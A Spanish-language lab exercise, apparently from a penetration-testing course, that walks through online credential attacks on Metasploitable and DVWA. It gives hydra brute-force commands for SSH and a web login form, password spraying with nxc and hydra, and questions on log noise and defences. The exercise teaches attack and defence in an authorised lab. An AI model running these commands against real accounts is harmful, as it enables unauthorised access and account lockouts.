# 🏋️ Ejercicio 02: Ataques de credenciales en línea

**Tiempo:** 55 min · **Blanco:** Metasploitable 2 o sala autorizada

> ⚖️ La fuerza bruta online puede bloquear cuentas. Solo contra laboratorio o salas autorizadas.

---

## 🎯 Objetivo

Atacar servicios en vivo con hydra y entender el spraying.

## Paso 1: SSH con hydra

```bash
hydra -l msfadmin -P /usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-100.txt ssh://192.168.56.X
```

**Responde:**
- ¿Encontró la contraseña? (Metasploitable: `msfadmin:msfadmin`).

## Paso 2: Formulario web

Contra DVWA u otra app de laboratorio:

```bash
hydra -L usuarios.txt -P claves.txt 192.168.56.X \
  http-post-form "/login.php:username=^USER^&password=^PASS^:Login failed"
```

**Responde:**
- ¿Cómo supiste qué texto indica el fallo?

## Paso 3: Password spraying

Con una lista de usuarios y **una** contraseña común:

```bash
nxc smb 192.168.56.X -u usuarios.txt -p 'Primavera2026!'
# o con hydra, invirtiendo:
hydra -L usuarios.txt -p 'Primavera2026!' ssh://192.168.56.X
```

**Responde:**
- ¿Por qué el spraying evita bloqueos que la fuerza bruta del paso 1 provocaría?

## Paso 4: Observa el ruido

Mira los logs del servicio atacado (`/var/log/auth.log` en el objetivo si tienes acceso).

**Responde:**
- ¿Cuántas entradas de fallo generó tu ataque? ¿Lo detectaría un defensor?

## Paso 5: Defensa

**Responde:**
- Lista tres defensas y di cuál neutraliza el ataque aunque la contraseña sea débil.

---

## ✅ Al terminar

- [ ] Ataqué SSH y un formulario web con hydra
- [ ] Hice password spraying
- [ ] Entiendo el ruido y las defensas

[← Cracking](01-cracking.md) · [Siguiente: Wordlists →](03-wordlists.md)